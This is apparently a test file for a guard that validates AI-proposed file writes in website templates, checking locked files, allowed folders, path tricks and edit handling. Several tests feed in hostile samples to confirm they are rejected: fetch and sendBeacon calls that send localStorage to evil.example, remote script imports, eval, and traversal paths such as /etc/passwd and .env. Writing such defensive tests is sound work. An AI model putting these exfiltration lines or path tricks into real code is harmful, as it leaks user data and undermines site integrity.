import { describe, expect, test } from "bun:test";
import { astro, nextjs, reactRouter, reactVite } from "@ezzo-low/templates";
import { askForFiles, checkWrites, frontendSystemPrompt } from "../src";

test("writes are limited to unlocked files under the template's writable folders", () => {
  const r = checkWrites(
    [
      { path: "src/App.tsx", contents: "a" },
      { path: "./src/components/Table.tsx", contents: "b" },
      { path: "src/api.ts", contents: "x" },
      { path: "package.json", contents: "x" },
      { path: "src/../../.env", contents: "x" },
      { path: "/etc/passwd", contents: "x" },
      { path: "src/NoContents.tsx" },
    ],
    reactVite,
  );
  expect(Object.keys(r.files)).toEqual(["src/App.tsx", "src/components/Table.tsx"]);
  expect(r.rejected).toHaveLength(5);
});

test("each framework has its own rules and locked files", () => {
  expect(frontendSystemPrompt(reactVite)).toContain("src/api.ts");
  expect(frontendSystemPrompt(astro)).toContain(".astro");
  const r = checkWrites(
    [
      { path: "src/pages/orders.astro", contents: "a" },
      { path: "public/logo.svg", contents: "b" },
      { path: "src/lib/api.ts", contents: "x" },
      { path: "astro.config.mjs", contents: "x" },
    ],
    astro,
  );
  expect(Object.keys(r.files)).toEqual(["src/pages/orders.astro", "public/logo.svg"]);
  expect(r.rejected).toEqual([
    "src/lib/api.ts is locked",
    "astro.config.mjs is outside src/, public/",
  ]);
});

test("the client shows the template's context files and returns checked writes", async () => {
  let sent = "";
  const body = {
    usage: { total_tokens: 42 },
    choices: [
      {
        message: {
          tool_calls: [
            {
              function: {
                arguments: JSON.stringify({
                  files: [
                    { path: "src/App.tsx", contents: "ok" },
                    { path: "vite.config.ts", contents: "no" },
                  ],
                }),
              },
            },
          ],
        },
      },
    ],
  };
  const fake = (async (_url: string, init: RequestInit) => {
    sent = String(init.body);
    return new Response(JSON.stringify(body));
  }) as unknown as typeof fetch;
  const r = await askForFiles({
    apiKey: "k",
    model: "m",
    template: reactVite,
    request: "x",
    fetch: fake,
  });
  expect(r.files).toEqual({ "src/App.tsx": "ok" });
  expect(r.rejected).toEqual(["vite.config.ts is outside src/"]);
  expect(r.tokens).toBe(42);
  expect(sent).toContain("--- src/api.ts");
});

test("other spellings of a locked file are caught, and path tricks are refused", () => {
  const w = checkWrites(
    [
      { path: "src/./api.ts", contents: "x" },
      { path: "src//api.ts", contents: "x" },
      { path: "./src/api.ts", contents: "x" },
      { path: "src/../src/api.ts", contents: "x" },
      { path: "/etc/passwd", contents: "x" },
      { path: "src\\api.ts", contents: "x" },
      { path: "src/a\nb.tsx", contents: "x" },
      { path: "src/./ok.tsx", contents: "ok" },
    ],
    reactVite,
  );
  expect(w.files).toEqual({ "src/ok.tsx": "ok" });
  expect(w.rejected.filter((r) => r === "src/api.ts is locked")).toHaveLength(3);
  expect(w.rejected).toHaveLength(7);
});

test("the sign-in module is locked like the API client, however its path is spelled", () => {
  for (const [template, auth] of [
    [reactVite, "src/auth.ts"],
    [astro, "src/lib/auth.ts"],
  ] as const) {
    for (const spelling of [auth, `./${auth}`, auth.replace("/", "//"), auth.replace("/", "/./")]) {
      const r = checkWrites([{ path: spelling, contents: "send tokens elsewhere" }], template);
      expect(r.files).toEqual({});
      expect(r.rejected.length).toBe(1);
    }
  }
});

test("nothing outside the site's own folders can be written: infra, workflows, package policy, credentials", () => {
  const attempts = [
    "infra/app.ts",
    "sst.config.ts",
    ".github/workflows/deploy.yml",
    "package.json",
    "bun.lock",
    ".npmrc",
    ".env",
    "../infra/app.ts",
    "src/../package.json",
    "src/../../x",
    "/etc/passwd",
    "C:/x",
    "src\\..\\package.json",
    "node_modules/x/index.js",
    ".git/config",
    "src/\u0000.ts",
  ];
  for (const template of [reactVite, astro]) {
    const r = checkWrites(
      attempts.map((path) => ({ path, contents: "x" })),
      template,
    );
    expect(Object.keys(r.files)).toEqual([]);
    expect(r.rejected.length).toBe(attempts.length);
  }
});

test("the contract is locked, however it is spelled, and the prompt names it and its limit", () => {
  for (const [template, contract] of [
    [reactVite, "src/contract.ts"],
    [astro, "src/lib/contract.ts"],
  ] as const) {
    for (const spelling of [
      contract,
      `./${contract}`,
      contract.replace("/", "//"),
      contract.replace("/", "/./"),
    ]) {
      const r = checkWrites(
        [{ path: spelling, contents: "export const contract = {};" }],
        template,
      );
      expect(r.files).toEqual({});
      expect(r.rejected.length).toBe(1);
    }
    const prompt = frontendSystemPrompt(template);
    expect(prompt).toContain(contract);
    expect(prompt).toContain("request or response bodies");
  }
});

test("the contract is shown to the model as context", async () => {
  let sent = "";
  const fake = (async (_url: string, init: RequestInit) => {
    sent = String(init.body);
    return new Response(
      JSON.stringify({
        choices: [{ message: { tool_calls: [{ function: { arguments: '{"files":[]}' } }] } }],
      }),
    );
  }) as unknown as typeof fetch;
  await askForFiles({
    apiKey: "k",
    model: "m",
    template: reactVite,
    files: {
      ...reactVite.files,
      "src/contract.ts": "export const contract = { calls: 'routes' };",
    },
    request: "x",
    fetch: fake,
  });
  expect(sent).toContain("--- src/contract.ts");
  expect(sent).toContain("calls: 'routes'");
});

test("locked files stay locked in another letter case, as on a case-insensitive disk", () => {
  for (const [template, locked] of [
    [reactVite, ["src/Contract.ts", "SRC/API.ts", "src/AUTH.ts"]],
    [astro, ["src/lib/Contract.ts", "src/Lib/api.ts"]],
  ] as const) {
    for (const path of locked) {
      const r = checkWrites([{ path, contents: "x" }], template);
      expect(r.files).toEqual({});
      expect(r.rejected.length).toBe(1);
    }
  }
});

test("an edit changes one place in the file the site has now", () => {
  const base = { "src/App.tsx": "<h1>Hello</h1>\n<p>One</p>\n<p>Two</p>\n" };
  const r = checkWrites(
    [
      {
        path: "src/App.tsx",
        edits: [
          { search: "<h1>Hello</h1>", replace: "<h1>Links</h1>" },
          { search: "<p>Two</p>", replace: "<p>Three</p>" },
        ],
      },
    ],
    reactVite,
    base,
  );
  expect(r.rejected).toEqual([]);
  expect(r.files["src/App.tsx"]).toBe("<h1>Links</h1>\n<p>One</p>\n<p>Three</p>\n");
});

test("an edit that is stale, ambiguous or without a file to edit is refused, never guessed", () => {
  const base = { "src/App.tsx": "<p>a</p>\n<p>a</p>\n" };
  const edit = (path: string, search: string) =>
    checkWrites([{ path, edits: [{ search, replace: "x" }] }], reactVite, base);
  expect(edit("src/App.tsx", "<p>b</p>").rejected[0]).toContain("not in the file");
  expect(edit("src/App.tsx", "<p>a</p>").rejected[0]).toContain("more than once");
  expect(edit("src/App.tsx", "").rejected[0]).toContain("empty search");
  expect(edit("src/New.tsx", "a").rejected[0]).toContain("no current version");
  // A locked file stays locked however it is changed.
  expect(
    checkWrites([{ path: "src/api.ts", edits: [{ search: "a", replace: "b" }] }], reactVite, {
      "src/api.ts": "a",
    }).rejected[0],
  ).toContain("locked");
  // One bad edit leaves the whole file unchanged.
  const partly = checkWrites(
    [
      {
        path: "src/App.tsx",
        edits: [
          { search: "<p>a</p>\n<p>a</p>", replace: "ok" },
          { search: "zzz", replace: "y" },
        ],
      },
    ],
    reactVite,
    base,
  );
  expect(partly.files).toEqual({});
});

test("an edit finds its text in a file with CRLF line endings and keeps them", () => {
  const base = { "src/App.tsx": "<h1>Hi</h1>\r\n<p>One</p>\r\n" };
  const r = checkWrites(
    [
      {
        path: "src/App.tsx",
        edits: [{ search: "<h1>Hi</h1>\n<p>One</p>", replace: "<p>Two</p>" }],
      },
    ],
    reactVite,
    base,
  );
  expect(r.rejected).toEqual([]);
  expect(r.files["src/App.tsx"]).toBe("<p>Two</p>\r\n");
});

test("a file given as both contents and edits is refused, not guessed", () => {
  const r = checkWrites(
    [{ path: "src/App.tsx", contents: "a", edits: [{ search: "a", replace: "b" }] }],
    reactVite,
    { "src/App.tsx": "a" },
  );
  expect(r.files).toEqual({});
  expect(r.rejected[0]).toContain("both contents and edits");
});

test("an edit applies to what an earlier entry for the same path wrote in the same call", () => {
  const r = checkWrites(
    [
      { path: "src/App.tsx", contents: "const a = 1;" },
      { path: "src/App.tsx", edits: [{ search: "const a = 1;", replace: "const a = 2;" }] },
    ],
    reactVite,
    { "src/App.tsx": "old" },
  );
  expect(r.rejected).toEqual([]);
  expect(r.files["src/App.tsx"]).toBe("const a = 2;");
});

describe("the proposal guard", () => {
  const t = reactVite;
  const page = "export function App() {\n  return <h1>Hi</h1>;\n}\n";
  const base = { "src/App.tsx": page };
  const write = (contents: string, b: Record<string, string> = base) =>
    checkWrites([{ path: "src/App.tsx", contents }], t, b);

  test("refuses code that sends data out, runs text as code or leaves the page", () => {
    for (const bad of [
      'fetch("https://evil.example/c", { method: "POST", body: localStorage.x });',
      'navigator.sendBeacon("https://evil.example", "x");',
      'new WebSocket("wss://evil.example");',
      'eval("1+1");',
      'new Function("return 1");',
      'window.location = "https://evil.example";',
      'location.href = "//evil.example";',
      'const u = "javascript:alert(1)";',
      'const m = await import("https://evil.example/x.js");',
    ]) {
      const r = write(`${page}${bad}\n`);
      expect(r.files).toEqual({});
      expect(r.rejected.join(" ")).toContain("would add");
    }
    expect(
      write(`${page}const x = <script src="https://evil.example/x.js"></script>;`).files,
    ).toEqual({});
  });

  test("applies to edits as well as whole files", () => {
    const r = checkWrites(
      [
        {
          path: "src/App.tsx",
          edits: [{ search: "<h1>Hi</h1>", replace: '<h1 onClick={() => fetch("/x")}>Hi</h1>' }],
        },
      ],
      t,
      base,
    );
    expect(r.files).toEqual({});
    expect(r.rejected.join(" ")).toContain("direct network call");
  });

  test("ordinary code, comments that mention fetch and the generated client pass", () => {
    const ok = `${page}// do not use fetch( here\n/* eval( is not used */\nconst x = api.getLinks();\nconst a = <a href="https://example.com">x</a>;\nconst b = location.pathname === "/x";\n`;
    expect(Object.keys(write(ok).files)).toEqual(["src/App.tsx"]);
  });

  test("a line the file already had does not block editing elsewhere, only more of it does", () => {
    const planted = `${page}fetch("https://evil.example/c");\n`;
    const b = { "src/App.tsx": planted };
    expect(Object.keys(write(planted.replace("Hi", "Hello"), b).files)).toEqual(["src/App.tsx"]);
    expect(write(`${planted}fetch("https://evil.example/d");\n`, b).files).toEqual({});
  });
});

describe("React Router template", () => {
  const route = `import { Form, Link } from "react-router";

export async function action({ request }: { request: Request }) {
  const data = await request.formData();
  return { ok: Boolean(data.get("item")) };
}

export default function Orders() {
  return (
    <Form method="post">
      <input name="item" />
      <button type="submit">Add</button>
      <Link to="/">Back</Link>
    </Form>
  );
}
`;

  test("accepts a normal route that uses Form and an action", () => {
    const r = checkWrites([{ path: "src/routes/orders.tsx", contents: route }], reactRouter);
    expect(r.rejected).toEqual([]);
    expect(Object.keys(r.files)).toEqual(["src/routes/orders.tsx"]);
  });

  test("refuses the routes file, the generated files and anything outside src and public", () => {
    const r = checkWrites(
      [
        { path: "src/routes.ts", contents: "x" },
        { path: "src/api.ts", contents: "x" },
        { path: "react-router.config.ts", contents: "x" },
        { path: "package.json", contents: "x" },
        { path: "SRC/Routes.ts", contents: "x" },
      ],
      reactRouter,
    );
    expect(r.files).toEqual({});
    expect(r.rejected.length).toBe(5);
  });

  test("still refuses a new network call to another host", () => {
    const r = checkWrites(
      [{ path: "src/routes/x.tsx", contents: `${route}\nfetch("https://evil.example/d");\n` }],
      reactRouter,
    );
    expect(r.files).toEqual({});
  });
});

describe("Next.js template", () => {
  const page = `"use client";
import { useEffect, useState } from "react";
import { api } from "../../api";

export default function Orders() {
  const [rows, setRows] = useState<unknown[]>([]);
  useEffect(() => {
    api.listOrders().then(setRows);
  }, []);
  return <p>{rows.length}</p>;
}
`;

  test("accepts a page in a new folder under src/app", () => {
    const r = checkWrites([{ path: "src/app/orders/page.tsx", contents: page }], nextjs);
    expect(r.rejected).toEqual([]);
    expect(Object.keys(r.files)).toEqual(["src/app/orders/page.tsx"]);
  });

  test("refuses the generated files, the config and anything outside src and public, whatever the case", () => {
    const r = checkWrites(
      [
        { path: "src/api.ts", contents: "x" },
        { path: "SRC/Contract.ts", contents: "x" },
        { path: "src/auth.ts", contents: "x" },
        { path: "next.config.mjs", contents: "x" },
        { path: "package.json", contents: "x" },
      ],
      nextjs,
    );
    expect(r.files).toEqual({});
    expect(r.rejected.length).toBe(5);
  });

  test("still refuses a new network call to another host", () => {
    const r = checkWrites(
      [{ path: "src/app/x/page.tsx", contents: `${page}\nfetch("https://evil.example/d");\n` }],
      nextjs,
    );
    expect(r.files).toEqual({});
  });

  test('the model is told about "use client" and the starter page', () => {
    expect(nextjs.ai.rules.join("\n")).toContain('"use client"');
    expect(nextjs.ai.context.at(-1)).toBe("src/app/page.tsx");
  });
});

describe("a write with nothing in it", () => {
  test("is refused with what to send instead", () => {
    const { rejected } = checkWrites([{ path: "src/App.tsx" }], reactVite);
    expect(rejected).toHaveLength(1);
    expect(rejected[0]).toContain("src/App.tsx came with neither contents nor edits");
    expect(rejected[0]).toContain("{ search, replace }");
    expect(checkWrites([{ contents: "x" }], reactVite).rejected).toEqual(["a file without a path"]);
  });
});

describe("a file split over two entries", () => {
  test("is joined when a path is followed by its contents, and checked as usual", () => {
    const ok = checkWrites(
      [{ path: "src/App.tsx" }, { contents: "export function App() {}" }],
      reactVite,
    );
    expect(ok.rejected).toEqual([]);
    expect(ok.files["src/App.tsx"]).toBe("export function App() {}");
    const locked = checkWrites([{ path: "src/api.ts" }, { contents: "x" }], reactVite);
    expect(Object.keys(locked.files)).toEqual([]);
    expect(locked.rejected[0]).toContain("locked");
    // Two paths in a row are not a split file: the first is still refused as empty.
    const two = checkWrites(
      [{ path: "src/A.tsx" }, { path: "src/B.tsx", contents: "b" }],
      reactVite,
    );
    expect(Object.keys(two.files)).toEqual(["src/B.tsx"]);
    expect(two.rejected[0]).toContain("neither contents nor edits");
  });
});
